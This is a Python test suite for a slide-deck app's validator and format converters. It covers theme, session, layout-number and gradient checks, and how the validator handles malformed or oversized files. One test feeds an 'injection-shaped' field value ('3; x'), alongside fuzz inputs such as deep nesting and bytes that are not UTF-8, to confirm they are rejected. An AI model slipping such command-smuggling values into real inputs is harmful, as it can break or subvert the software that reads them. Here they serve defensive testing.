        ok("compact → expand round-trip preserves studyNotes.glossary")
    else:
        fail("compact → expand round-trip studyNotes.glossary")

    # 7. Turbo round-trip
    deck = minimal_deck()
    turbo = turbo_deck(copy.deepcopy(deck))
    # Turbo slides are positional arrays; slide 0 should now have length 11 (10 base + optional position 10)
    slide0_arr = turbo[1][0][1][0][3][0]  # deck → lanes → lane0 → items → item0 → slides → slide0
    if len(slide0_arr) >= 11 and isinstance(slide0_arr[10], dict) and slide0_arr[10].get("text"):
        ok("turbo_deck emits position 10 with studyNotes for carrying slides")
    else:
        fail("turbo_deck emits position 10 with studyNotes", f"slide0 len={len(slide0_arr)}")

    # Slide 1 (no studyNotes) should still be length 10 — backward compatible shape
    slide1_arr = turbo[1][0][1][0][3][1]
    if len(slide1_arr) == 10:
        ok("turbo_deck keeps length 10 for slides without studyNotes (backward compat)")
    else:
        fail("turbo_deck backward-compat length for non-studyNotes slide", f"got len={len(slide1_arr)}")

    unturbo = unturbo_deck(copy.deepcopy(turbo))
    sn_unturbo = unturbo.get("lanes", [{}])[0].get("items", [{}])[0].get("slides", [{}])[0].get("studyNotes")
    if sn_unturbo and sn_unturbo.get("text") == deck["lanes"][0]["items"][0]["slides"][0]["studyNotes"]["text"]:
        ok("turbo → unturbo round-trip preserves studyNotes.text")
    else:
        fail("turbo → unturbo round-trip studyNotes.text")

    # 8. Part-file presence checks
    slides_src = open(os.path.join(PARTS_DIR, "part-slides.jsx"), encoding="utf-8").read()
    if "function StaticStudyPanel" in slides_src and "function StudentPanel" in slides_src:
        ok("StudentPanel + StaticStudyPanel exist in part-slides.jsx")
    else:
        fail("StudentPanel + StaticStudyPanel missing")
    if "data-study-panel" in slides_src:
        ok("data-study-panel test hook present")
    else:
        fail("data-study-panel hook missing")
    if "data-study-marker" in slides_src:
        ok("data-study-marker marker hook present in part-slides.jsx")
    else:
        fail("data-study-marker hook missing in part-slides.jsx")

    list_src = open(os.path.join(PARTS_DIR, "part-list.jsx"), encoding="utf-8").read()
    if "studyNotes" in list_src and "data-study-marker" in list_src:
        ok("TOC row study marker present in part-list.jsx")
    else:
        fail("TOC row study marker missing in part-list.jsx")

    blocks_src = open(os.path.join(PARTS_DIR, "part-blocks.jsx"), encoding="utf-8").read()
    if "function GlossaryLink" in blocks_src and "data-xray-term" in blocks_src:
        ok("GlossaryLink component + X-Ray hook present in part-blocks.jsx")
    else:
        fail("GlossaryLink component missing in part-blocks.jsx")
    # Regression canary: parseInline link extraction regex
    if "\\u0000LINK" in blocks_src and "linkTokens" in blocks_src:
        ok("parseInline link sentinel tokenizer present")
    else:
        fail("parseInline link sentinel tokenizer missing")

    # 9. sanitizeStudyNotes exists + wires in to sanitizeSlide
    imports_src = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()
    if "function sanitizeStudyNotes" in imports_src and "sanitizeStudyNotes(clean.studyNotes)" in imports_src:
        ok("sanitizeStudyNotes wired into sanitizeSlide")
    else:
        fail("sanitizeStudyNotes not wired into sanitizeSlide")


# ━━━ Deck theme tokens + fonts (v13.102) ━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# validate.py: a theme bg/fg satisfies the slide bg/color checks; a bad theme
# value is a warning (exit 0), matching the app's sanitizeTheme (drop, not fail).
def test_deck_theme_validate():
    print("\n── Deck Theme (validate.py) ──")

    def deck(theme=None, slide_extra=None, plain=True):
        s = {"title": "S", "duration": 60, "blocks": [{"type": "heading", "text": "Hi"}]}
        if not plain:
            s.update({"bg": "#0f172a", "color": "#e2e8f0"})
        s.update(slide_extra or {})
        d = {"deckTitle": "Theme Test",
             "lanes": [{"title": "Main", "items": [{"title": "T", "status": "done", "slides": [s]}]}]}
        if theme is not None:
            d["theme"] = theme
        return d

    def run_validate(d):
        tmpdir = tempfile.mkdtemp()
        try:
            p = os.path.join(tmpdir, "t.vela")
            with open(p, "w", encoding="utf-8") as f:
                json.dump(d, f)
            return subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), p],
                                  capture_output=True, text=True)
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    good = {"id": "agentia", "tokens": {"bg": "#0a0f1c", "fg": "#e3e8ff", "accent": "#38f"},
            "fonts": {"display": "plus-jakarta", "body": "dm-sans", "mono": "jetbrains-mono"}}
    r = run_validate(deck(good))
    if r.returncode == 0 and "theme" not in r.stdout and "Missing 'bg'" not in r.stdout:
        ok("validate.py: deck theme bg/fg cover slides with no bg/color")
    else:
        fail("validate.py: deck theme bg/fg cover slides with no bg/color", r.stdout + r.stderr)

    r = run_validate(deck(None, {"theme": {"tokens": {"bg": "#fff"}}}))
    if r.returncode == 0 and "Missing 'bg'" not in r.stdout:
        ok("validate.py: per-slide theme bg covers that slide")
    else:
        fail("validate.py: per-slide theme bg covers that slide", r.stdout + r.stderr)

    r = run_validate(deck(None))
    if r.returncode != 0 and "Missing 'bg'" in r.stdout:
        ok("validate.py: no theme and no bg is still an error")
    else:
        fail("validate.py: no theme and no bg is still an error", r.stdout + r.stderr)

    # Contrast check uses the effective bg (slide.theme bg token), not the default.
    r = run_validate(deck(None, {"color": "#000000", "theme": {"tokens": {"bg": "#ffffff"}}}))
    if r.returncode == 0 and "Auto-fixed" not in r.stdout:
        ok("validate.py: contrast check uses the slide theme bg")
    else:
        fail("validate.py: contrast check uses the slide theme bg", r.stdout + r.stderr)

    r = run_validate(deck(None, {"color": "#ffffff", "theme": {"tokens": {"bg": "#fff"}}}))
    if r.returncode == 0 and "light-on-light" in r.stdout:
        ok("validate.py: short-hex theme bg gets the same contrast check")
    else:
        fail("validate.py: short-hex theme bg gets the same contrast check", r.stdout + r.stderr)

    r = run_validate(deck(None, {"color": "#ffffff", "bgGradient": "linear-gradient(#000, #111)",
                                 "theme": {"tokens": {"bg": "#ffffff"}}}))
    if r.returncode == 0 and "Auto-fixed" not in r.stdout:
        ok("validate.py: a bgGradient covers the theme bg in the contrast check")
    else:
        fail("validate.py: a bgGradient covers the theme bg in the contrast check", r.stdout + r.stderr)

    r = run_validate(deck(None, {"theme": {"id": "pop", "tokens": {"bg": "#fff"}}}))
    if r.returncode == 0 and "theme.id ignored on a slide" in r.stdout:
        ok("validate.py warns on a slide-level theme id")
    else:
        fail("validate.py warns on a slide-level theme id", r.stdout + r.stderr)

    for theme, why in [
        ("dark", "must be an object"),
        ({"tokens": {"bg": "url(x)"}}, "must be a hex colour"),
        ({"tokens": {"shadow": "#000"}}, "unknown token"),
        ({"fonts": {"body": "Comic Sans"}}, "unknown font"),
        ({"fonts": {"title": "sora"}}, "unknown role"),
        ({"id": ["pop"], "tokens": {"bg": "#000"}}, "theme.id ignored"),
        ({"id": {"x": 1}, "tokens": {"bg": "#000"}}, "theme.id ignored"),
    ]:
        r = run_validate(deck(theme, plain=False))
        if r.returncode == 0 and why in r.stdout:
            ok(f"validate.py warns (exit 0) on theme: {why}")
        else:
            fail(f"validate.py warns (exit 0) on theme: {why}", f"rc={r.returncode} " + r.stdout + r.stderr)

    # One font/token list in two languages: validate.py must match the app's.
    src = open(os.path.join(REPO_ROOT, "src", "parts", "part-imports.jsx"), encoding="utf-8").read()
    m = re.search(r"const THEME_FONT_STACKS = new Map\(\[(.*?)\]\);", src, re.S)
    js_fonts = set(re.findall(r'\["([a-z0-9-]+)",', m.group(1))) if m else set()
    m2 = re.search(r"const THEME_TOKEN_KEYS = \[(.*?)\];", src)
    js_tokens = tuple(re.findall(r'"([a-z0-9]+)"', m2.group(1))) if m2 else ()
    sys.path.insert(0, SCRIPTS)
    try:
        import validate as _v
    finally:
        sys.path.pop(0)
    if js_fonts and js_fonts == set(_v.THEME_FONT_IDS) and js_tokens == tuple(_v.THEME_TOKEN_KEYS):
        ok("validate.py theme font ids and token keys match part-imports.jsx")
    else:
        fail("validate.py theme font ids and token keys match part-imports.jsx", f"{js_fonts} {js_tokens}")


# ━━━ Deck-level session (v13.80) ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# validate.py warns (exit 0) on a session the app would drop (sanitizeSession).
def test_deck_session():
    print("\n── Deck Session ──")
    T0 = 1700000000000

    def deck_with(extra):
        s = {"title": "S", "bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6",
             "duration": 60, "blocks": [{"type": "heading", "text": "Hi", "size": "2xl"}]}
        d = {"deckTitle": "Session Test",
             "lanes": [{"title": "Main", "items": [{"title": "T", "status": "done", "slides": [s]}]}]}
        d.update(extra)
        return d

    def run_validate(deck):
        tmpdir = tempfile.mkdtemp()
        try:
            p = os.path.join(tmpdir, "s.vela")
            with open(p, "w", encoding="utf-8") as f:
                json.dump(deck, f)
            return subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), p],
                                  capture_output=True, text=True)
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    for extra, label in [
        ({}, "absent"),
        ({"session": {"start": T0, "end": T0 + 60000}}, "1 min"),
        ({"session": {"start": T0, "end": T0 + 86400000}}, "24 h"),
    ]:
        r = run_validate(deck_with(extra))
        if r.returncode == 0 and "session ignored" not in r.stdout:
            ok(f"validate.py accepts session {label} without warning")
        else:
            fail(f"validate.py accepts session {label} without warning", r.stdout + r.stderr)

    # Each warning states the real reason (static text, never deck text).
    OBJ, TYPE, RANGE = "must be an object", "whole-number epoch milliseconds", "out of range"
    ORDER, LEN = "end must be after start", "length must be 1 min to 24 h"
    for val, label, why in [
        ("x", "string", OBJ), (None, "null", OBJ), ([T0, T0 + 60000], "array", OBJ),
        ({"start": str(T0), "end": T0 + 60000}, "numeric string", TYPE),
        ({"start": T0 + 0.5, "end": T0 + 60000}, "float", TYPE),
        ({"start": True, "end": T0 + 60000}, "bool", TYPE),
        ({"start": T0, "end": T0}, "end == start", ORDER),
        ({"start": T0, "end": T0 - 60000}, "end < start", ORDER),
        ({"start": T0, "end": T0 + 59999}, "< 1 min", LEN),
        ({"start": T0, "end": T0 + 86400001}, "> 24 h", LEN),
        ({"start": 946684799999, "end": 946684799999 + 60000}, "before 2000", RANGE),
        ({"start": 4102444800001 - 60000, "end": 4102444800001}, "after 2100", RANGE),
        ({"start": 4102444800001, "end": T0}, "start after 2100, end in range", RANGE),
        ({"start": T0, "end": 946684799999}, "end before 2000", RANGE),
        ({"start": T0}, "missing end", TYPE),
    ]:
        r = run_validate(deck_with({"session": val}))
        if r.returncode == 0 and "session ignored by the app" in r.stdout and why in r.stdout:
            ok(f"validate.py warns (exit 0) on session {label}: {why}")
        else:
            fail(f"validate.py warns (exit 0) on session {label}", f"rc={r.returncode} " + r.stdout + r.stderr)

    try:
        with open(TEMPLATE, encoding="utf-8") as f:
            mono = f.read()
    except Exception as e:
        fail("read monolith for session wiring", str(e))
        return
    for needle, label in [
        ("function sanitizeSession(", "sanitizeSession in monolith"),
        ('case "SET_SESSION"', "SET_SESSION reducer case in monolith"),
        ("session: sanitizeSession(raw.session)", "validateAndSanitizeDeck always sets session"),
        ("session: sanitized.session,", "local live update uses sanitized session"),
        ("...(s.session ? { session: s.session } : {})", "local file payload carries session only when set"),
    ]:
        if needle in mono:
            ok(label)
        else:
            fail(label)
    n = mono.count("if (save.session) deck.session = save.session;")
    if n == 2:
        ok(".vela and standalone exports carry session only when set")
    else:
        fail(".vela and standalone exports carry session only when set", f"found {n}")
    n = mono.count("resanitizeLoadedSession(data);") + mono.count("resanitizeLoadedSession(payload);")
    if n == 3:
        ok("storage reload re-sanitizes session on all 3 paths")
    else:
        fail("storage reload re-sanitizes session on all 3 paths", f"found {n}")


# ━━━ Slide Numeric Layout Fields (imageCols & friends) ━━━━━━━━━━━━
# The app clamps these at deck ingress (SLIDE_NUMERIC_BOUNDS in
# part-imports.jsx). validate.py must flag the same bad values at author time so
# a deck never silently renders with a number the author did not write, and the
# turbo format must carry imageCols instead of dropping it on round-trip.
def test_slide_numeric_fields():
    print("\n── Slide Numeric Layout Fields ──")

    sys.path.insert(0, SCRIPTS)
    try:
        from vela import expand_deck, compact_deck, turbo_deck, unturbo_deck
    except Exception as e:
        fail("Import vela.py helpers", str(e))
        return

    def deck_with(slide_extra):
        s = {"title": "S", "bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6",
             "duration": 60, "blocks": [{"type": "heading", "text": "Hi", "size": "2xl"}]}
        s.update(slide_extra)
        return {"deckTitle": "Numeric Test",
                "lanes": [{"title": "Main", "items": [{"title": "T", "status": "done", "slides": [s]}]}]}

    def run_validate(deck):
        tmpdir = tempfile.mkdtemp()
        try:
            p = os.path.join(tmpdir, "n.vela")
            with open(p, "w", encoding="utf-8") as f:
                json.dump(deck, f)
            return subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), p],
                                  capture_output=True, text=True)
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    # 1. Valid values are accepted
    for extra, label in [
        ({"imageCols": 3}, "imageCols: 3"),
        ({"imageCols": 1}, "imageCols: 1 (lower bound)"),
        ({"imageCols": 6}, "imageCols: 6 (upper bound)"),
        ({"gap": 16, "splitGap": 32, "contentFlex": 3, "imageFlex": 2}, "gap/splitGap/flex ratios"),
        ({}, "fields absent entirely"),
    ]:
        r = run_validate(deck_with(extra))
        if r.returncode == 0:
            ok(f"validate.py accepts {label}")
        else:
            fail(f"validate.py accepts {label}", r.stdout + r.stderr)

    # 2. Invalid values are rejected with a specific message
    for extra, needle, label in [
        ({"imageCols": 0}, "out of range", "imageCols: 0 (below range)"),
        ({"imageCols": 7}, "out of range", "imageCols: 7 (above range)"),
        ({"imageCols": 2147483647}, "out of range", "imageCols: 2147483647"),
        ({"imageCols": -1}, "out of range", "imageCols: -1"),
        ({"imageCols": "3"}, "must be a number", "imageCols: \"3\" (string)"),
        ({"imageCols": "3; x"}, "must be a number", "imageCols: \"3; x\" (injection-shaped)"),
        ({"imageCols": True}, "must be a number", "imageCols: true (bool)"),
        ({"imageCols": None}, "must be a number", "imageCols: null"),
        ({"imageCols": [3]}, "must be a number", "imageCols: [3]"),
        ({"imageCols": 2.5}, "whole number", "imageCols: 2.5 (fractional)"),
        ({"gap": 5000}, "out of range", "gap: 5000"),
        ({"gap": "16px"}, "must be a number", "gap: \"16px\""),
        ({"splitGap": -5}, "out of range", "splitGap: -5"),
        ({"contentFlex": 1e6}, "out of range", "contentFlex: 1e6"),
        ({"imageFlex": "wide"}, "must be a number", "imageFlex: \"wide\""),
    ]:
        r = run_validate(deck_with(extra))
        out = r.stdout + r.stderr
        if r.returncode != 0 and needle in out:
            ok(f"validate.py rejects {label}")
        else:
            fail(f"validate.py rejects {label}", f"rc={r.returncode} out={out[:300]}")

    # 3. imageCols survives the compact round-trip (unknown slide keys pass through)
    deck = deck_with({"imageCols": 4})
    rt = expand_deck(compact_deck(copy.deepcopy(deck)))
    if rt["lanes"][0]["items"][0]["slides"][0].get("imageCols") == 4:
        ok("compact → expand round-trip preserves imageCols")
    else:
        fail("compact → expand round-trip imageCols",
             f"got {rt['lanes'][0]['items'][0]['slides'][0].get('imageCols')!r}")

    # 4. imageCols survives the turbo round-trip (positional — needs registration)
    turbo = turbo_deck(copy.deepcopy(deck))
    back = unturbo_deck(copy.deepcopy(turbo))
    if back["lanes"][0]["items"][0]["slides"][0].get("imageCols") == 4:
        ok("turbo → unturbo round-trip preserves imageCols")
    else:
        fail("turbo → unturbo round-trip imageCols",
             f"got {back['lanes'][0]['items'][0]['slides'][0].get('imageCols')!r}")

    # A slide with neither studyNotes nor imageCols keeps the length-10 shape
    plain = turbo_deck(deck_with({}))
    if len(plain[1][0][1][0][3][0]) == 10:
        ok("turbo keeps length 10 for slides without studyNotes/imageCols")
    else:
        fail("turbo backward-compat length", f"len={len(plain[1][0][1][0][3][0])}")

    # imageCols without studyNotes still decodes (null placeholder at position 10)
    arr = turbo[1][0][1][0][3][0]
    if len(arr) == 12 and arr[10] is None and arr[11] == 4:
        ok("turbo emits a null studyNotes placeholder before imageCols")
    else:
        fail("turbo imageCols positional encoding", f"arr tail={arr[10:]!r}")

    # 5. Source-of-truth parity: the JS and Python bound tables must agree
    imports_src = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()
    m = re.search(r'const SLIDE_NUMERIC_BOUNDS = \{(.*?)\n\};', imports_src, re.S)
    if not m:
        fail("SLIDE_NUMERIC_BOUNDS present in part-imports.jsx")
    else:
        js_bounds = {k: (lo, hi, flag) for k, lo, hi, flag in
                     re.findall(r'(\w+):\s*\[([-\d.]+),\s*([-\d.]+),\s*(true|false)\]', m.group(1))}
        sys.path.insert(0, SCRIPTS)
        import importlib
        vmod = importlib.import_module("validate")
        importlib.reload(vmod)
        py_bounds = vmod.SLIDE_NUMERIC_BOUNDS
        mismatches = []
        if set(js_bounds) != set(py_bounds):
            mismatches.append(f"key sets differ: js={sorted(js_bounds)} py={sorted(py_bounds)}")
        for k in set(js_bounds) & set(py_bounds):
            lo, hi, is_int = py_bounds[k]
            if (float(js_bounds[k][0]) != float(lo) or float(js_bounds[k][1]) != float(hi)
                    or (js_bounds[k][2] == "true") != bool(is_int)):
                mismatches.append(f"{k}: js={js_bounds[k]} py={py_bounds[k]}")
        if not mismatches:
            ok("validate.py SLIDE_NUMERIC_BOUNDS matches part-imports.jsx")
        else:
            fail("SLIDE_NUMERIC_BOUNDS drift", "; ".join(mismatches))

    # 6. imageCols is documented where slide keys are registered
    schema = open(os.path.join(SKILL_DIR, "references", "block-schema.md"), encoding="utf-8").read()
    if "imageCols" in schema:
        ok("imageCols documented in block-schema.md")
    else:
        fail("imageCols missing from block-schema.md")
    if "imageCols" in imports_src.split("const BLOCK_REFERENCE")[1][:2000]:
        ok("imageCols listed in the in-app BLOCK_REFERENCE slide schema")
    else:
        fail("imageCols missing from BLOCK_REFERENCE")

    # 7. The sink re-clamps too (belt-and-braces at the consumption site).
    #    Lives in SlideContent (part-canvas.jsx), split out of part-blocks.jsx.
    canvas_src = open(os.path.join(PARTS_DIR, "part-canvas.jsx"), encoding="utf-8").read()
    if "Math.min(6, Math.max(1, slide.imageCols | 0))" in canvas_src:
        ok("imageCols re-clamped at the render sink")
    else:
        fail("imageCols sink clamp missing in part-canvas.jsx")


def test_validate_total_on_hostile_shapes():
    """validate.py reads an untrusted file: a value of the wrong JSON type must
    give an error line (or be skipped), never a traceback."""
    print("\n── validate.py is total on wrong-type deck values ──")
    import contextlib, importlib, io
    sys.path.insert(0, SCRIPTS)
    vmod = importlib.import_module("validate")
    importlib.reload(vmod)

    def nested(n, leaf=None):
        v = leaf
        for _ in range(n):
            v = [v]
        return v

    hostile = [None, {}, [], [None], [[None]], {"toString": 1}, {"type": {}}, {"type": []}, {"items": 5},
               5, -1, 0, float("inf"), True, False, "", "x", "S", "#", nested(50), "<" * 50000]

    def good_slide():
        return {"bg": "#0f172a", "color": "#e2e8f0", "duration": 60,
                "blocks": [{"type": "heading", "text": "Hi"}]}

    def deck_of(slide):
        return {"deckTitle": "T", "lanes": [{"title": "L", "items": [{"title": "I", "slides": [slide]}]}]}

    cases = []
    for h in hostile:
        cases.append(("deck", h))
        cases.append(("lanes", {"deckTitle": "T", "lanes": h}))
        cases.append(("lane", {"deckTitle": "T", "lanes": [h]}))
        cases.append(("lane.items", {"deckTitle": "T", "lanes": [{"items": h}]}))
        cases.append(("item", {"deckTitle": "T", "lanes": [{"items": [h]}]}))
        cases.append(("item.slides", {"deckTitle": "T", "lanes": [{"items": [{"slides": h}]}]}))
        cases.append(("slide", deck_of(h)))
        cases.append(("session", dict(deck_of(good_slide()), session=h)))
        cases.append(("deckTitle", dict(deck_of(good_slide()), deckTitle=h)))
        for k in ("duration", "bg", "bgGradient", "color", "blocks", "L", "R", "layout", "studyNotes",
                  "story", "imageCols", "gap", "title"):
            sl = good_slide(); sl[k] = h
            cases.append((f"slide.{k}", deck_of(sl)))
        for k in ("text", "diagram", "questions", "glossary"):
            sl = good_slide(); sl["studyNotes"] = {"text": "t", k: h}
            cases.append((f"studyNotes.{k}", deck_of(sl)))
        for col in ("blocks", "L", "R"):
            sl = good_slide(); sl[col] = [h, {"type": h}]
            cases.append((f"{col}[]", deck_of(sl)))
            for bt in ("grid", "checklist", "flow", "bullets"):
                sl = good_slide()
                sl[col] = [{"type": bt, "items": h}, {"type": bt, "items": [h, {"blocks": h, "label": h, "bg": h}]}]
                cases.append((f"{col} {bt}.items", deck_of(sl)))

    tmpdir = tempfile.mkdtemp()
    failures = []
    try:
        p = os.path.join(tmpdir, "h.vela")

        def run(label, text):
            with open(p, "w", encoding="utf-8") as f:
                f.write(text)
            try:
                with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                    res = vmod.validate(p)
                if not (isinstance(res, tuple) and len(res) == 3 and isinstance(res[0], list)):
                    failures.append(f"{label}: bad result")
            except SystemExit:
                pass  # a clean, deliberate exit of the format expander
            except BaseException as e:  # noqa: BLE001 - the test is about ANY exception
                failures.append(f"{label}: {type(e).__name__}")

        for label, deck in cases:
            run(label, json.dumps(deck))
        sl = good_slide(); sl["blocks"] = [{"type": "grid", "items": nested(400, {"bg": "x"})}]
        run("deep block tree", json.dumps(deck_of(sl)))
        run("deep JSON", "[" * 100000 + "]" * 100000)

        if not failures:
            ok(f"validate() returns a result for {len(cases) + 2} wrong-type decks (no exception)")
        else:
            fail("validate() raised on a wrong-type deck", "; ".join(failures[:6]) + f" ({len(failures)} total)")

        # File content that the JSON reader refuses: each one is an error
        # result (API) and exit code 1 with no traceback (CLI).
        cli = [sys.executable, os.path.join(SCRIPTS, "validate.py")]
        raw_cases = [
            ("empty file", b""),
            ("bytes that are not UTF-8", b'{"deckTitle": "\xff\xfe"}'),
            ("byte order mark", b"\xef\xbb\xbf" + json.dumps(deck_of(good_slide())).encode("utf-8")),
            ("integer with too many digits", ('{"deckTitle":"T","lanes":[],"n":' + "9" * 5000 + "}").encode("ascii")),
            ("text that is not JSON", b"{not json"),
        ]
        bad = []
        for label, data in raw_cases:
            with open(p, "wb") as f:
                f.write(data)
            try:
                with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                    errs = vmod.validate(p)[0]
                if not errs:
                    bad.append(f"{label}: no error")
            except BaseException as e:  # noqa: BLE001 - the test is about ANY exception
                bad.append(f"{label}: {type(e).__name__}")
            r = subprocess.run(cli + [p], capture_output=True, text=True)
            if r.returncode != 1 or "Traceback" in (r.stdout + r.stderr):
                bad.append(f"{label}: CLI exit {r.returncode}")
        try:
            if not vmod.validate(os.path.join(tmpdir, "no-such-file.vela"))[0]:
                bad.append("missing file: no error")
        except BaseException as e:  # noqa: BLE001
            bad.append(f"missing file: {type(e).__name__}")
        if not bad:
            ok(f"validate.py gives an error result for {len(raw_cases) + 1} files that cannot be read as JSON (API + CLI, no traceback)")
        else:
            fail("validate.py on a file that cannot be read as JSON", "; ".join(bad[:6]))

        # The report is bounded: a large deck with an error in each slide ends
        # fast, with a fixed number of lines and an error result.
        many = {"deckTitle": "T", "lanes": [{"title": "L", "items": [{"title": "I", "slides": [
            {"duration": "x", "blocks": [5, {"type": "nope"}], "L": 5} for _ in range(40000)]}]}]}
        with open(p, "w", encoding="utf-8") as f:
            json.dump(many, f)
        t0 = time.time()
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            errs = vmod.validate(p)[0]
        dt = time.time() - t0
        if len(errs) == vmod.MAX_REPORTED and errs[-1].startswith("Validation stopped") and dt < 10:
            ok(f"validate.py stops at {vmod.MAX_REPORTED} report lines on a deck with an error in each of 40000 slides ({dt:.1f} s)")
        else:
            fail("validate.py report limit", f"{len(errs)} lines in {dt:.1f} s; last: {errs[-1][:80] if errs else ''}")
        r = subprocess.run(cli + [p], capture_output=True, text=True)
        if r.returncode == 1 and "Traceback" not in (r.stdout + r.stderr) and "Validation stopped" in r.stdout:
            ok("CLI: the bounded report is an error result (exit 1), no traceback")
        else:
            fail("CLI: bounded report", (r.stdout + r.stderr)[-300:])

        # The stop is for ERRORS only. A valid deck with more warnings than
        # the limit stays valid: exit 0, complete stats, a bounded warning list.
        warn_deck = {"deckTitle": "T", "lanes": [{"title": "L", "items": [{"title": "I", "slides": [
            {"bg": "#0f172a", "duration": 60, "blocks": [{"type": "heading", "text": "Hi"}]} for _ in range(300)]}]}]}
        with open(p, "w", encoding="utf-8") as f:
            json.dump(warn_deck, f)
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            errs, warns, st = vmod.validate(p)
        if (not errs and st["slides"] == 300 and st["blocks"] == 300 and st["duration"] == 300 * 60
                and len(warns) == vmod.MAX_REPORTED + 1 and re.fullmatch(r"10[0-9] more warnings not shown", warns[-1])):
            ok("validate.py: 300 warnings give a valid result, complete stats and a bounded warning list")
        else:
            fail("validate.py: 300 warnings", f"errors={errs[:2]} warnings={len(warns)} last={warns[-1][:60] if warns else ''} stats={st}")
        r = subprocess.run(cli + [p], capture_output=True, text=True)
        if r.returncode == 0 and re.search(r"30[0-9] warnings:", r.stdout) and re.search(r"10[0-9] more warnings not shown", r.stdout) and "300 slides" in r.stdout:
            ok("CLI: a deck with 300 warnings is valid (exit 0)")
        else:
            fail("CLI: 300 warnings", f"exit {r.returncode}: " + (r.stdout + r.stderr)[-300:])
        r = subprocess.run([sys.executable, os.path.join(os.path.dirname(cli[-1]), "vela.py"), "deck", "validate", p, "--json"], capture_output=True, text=True)
        try:
            vj = json.loads(r.stdout)
        except ValueError:
            vj = {}
        if r.returncode == 0 and vj.get("success") is True and vj.get("valid") is True:
            ok("vela.py deck validate --json: success for a deck with 300 warnings")
        else:
            fail("vela.py deck validate --json: 300 warnings", f"exit {r.returncode}: " + (r.stdout + r.stderr)[:300])
        # 300 errors: an error result (exit 1) and a bounded report.
        err_deck = {"deckTitle": "T", "lanes": [{"title": "L", "items": [{"title": "I", "slides": [
            {"bg": "#0f172a", "color": "#fff", "duration": 60, "blocks": [{"type": "nope"}]} for _ in range(300)]}]}]}
        with open(p, "w", encoding="utf-8") as f:
            json.dump(err_deck, f)
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            errs = vmod.validate(p)[0]
        r = subprocess.run(cli + [p], capture_output=True, text=True)
        if len(errs) == vmod.MAX_REPORTED and errs[-1].startswith("Validation stopped") and r.returncode == 1:
            ok("validate.py: 300 errors give an error result (exit 1) and a bounded report")
        else:
            fail("validate.py: 300 errors", f"{len(errs)} lines, exit {r.returncode}")

        # A wrong-type duration is an error, and the CLI prints no traceback.
        sl = good_slide(); sl["duration"] = "60"
        with open(p, "w", encoding="utf-8") as f:
            json.dump(deck_of(sl), f)
        r = subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), p], capture_output=True, text=True)
        if r.returncode == 1 and "Traceback" not in (r.stdout + r.stderr) and "'duration' must be a number" in r.stdout:
            ok("CLI: wrong-type duration is a validation error, no traceback")
        else:
            fail("CLI: wrong-type duration", (r.stdout + r.stderr)[-300:])
        with open(p, "w", encoding="utf-8") as f:
            json.dump(deck_of(good_slide()), f)
        r = subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), p], capture_output=True, text=True)
        if r.returncode == 0:
            ok("CLI: a valid deck still passes")
        else:
            fail("CLI: a valid deck still passes", (r.stdout + r.stderr)[-300:])
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


# ━━━ Gradient in a solid-color bg field (meridian CR02) ━━━━━━━━━━━
# The app renders slide `bg` (and block bg / iconBg / headerBg) through
# cssColor(), a fail-closed solid-color allowlist, so a gradient there is
# dropped and the default color shows. validate.py must report it and point
# the author to `bgGradient`.
def test_bg_gradient_validation():
    print("\n── Gradient in solid-color bg fields (validate.py) ──")
    G = "linear-gradient(135deg, #0f172a 0%, #1e3a5f 100%)"

    def deck_with(slide_extra, blocks=None):
        s = {"title": "S", "bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6",
             "duration": 60, "blocks": blocks or [{"type": "heading", "text": "Hi", "size": "2xl"}]}
        s.update(slide_extra)
        return {"deckTitle": "Gradient Test",
                "lanes": [{"title": "Main", "items": [{"title": "T", "status": "done", "slides": [s]}]}]}

    def run_validate(deck):
        tmpdir = tempfile.mkdtemp()
        try:
            p = os.path.join(tmpdir, "g.vela")
            with open(p, "w", encoding="utf-8") as f:
                json.dump(deck, f)
            r = subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), p],
                               capture_output=True, text=True)
            return r.returncode, r.stdout + r.stderr
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    # 1. Gradient in slide bg (no bgGradient) → error naming the slide + bgGradient
    rc, out = run_validate(deck_with({"bg": G}))
    if rc != 0 and "L1/I1/S1: 'bg' contains a CSS gradient" in out and "'bgGradient'" in out:
        ok("validate.py rejects a gradient in slide bg and names the slide + bgGradient")
    else:
        fail("validate.py gradient in slide bg", f"rc={rc} out={out[:400]}")

    # 2. Same, with a valid bgGradient beside it, other gradient functions, any case
    for extra, label in [
        ({"bg": G, "bgGradient": G}, "gradient in bg even when bgGradient is set"),
        ({"bg": "radial-gradient(circle, #000, #fff)"}, "radial-gradient in bg"),
        ({"bg": "repeating-linear-gradient(90deg, #000 0 10px, #fff 10px 20px)"}, "repeating gradient in bg"),
        ({"bg": "LINEAR-GRADIENT (90deg, #000, #fff)"}, "upper-case gradient in bg"),
    ]:
        rc, out = run_validate(deck_with(extra))
        if rc != 0 and "'bg' contains a CSS gradient" in out:
            ok(f"validate.py rejects {label}")
        else:
            fail(f"validate.py rejects {label}", f"rc={rc} out={out[:300]}")

    # 3. No false positives: solid bg, gradient correctly in bgGradient only
    for extra, label in [
        ({}, "solid hex bg"),
        ({"bg": "rgb(15, 23, 42)"}, "solid rgb() bg"),
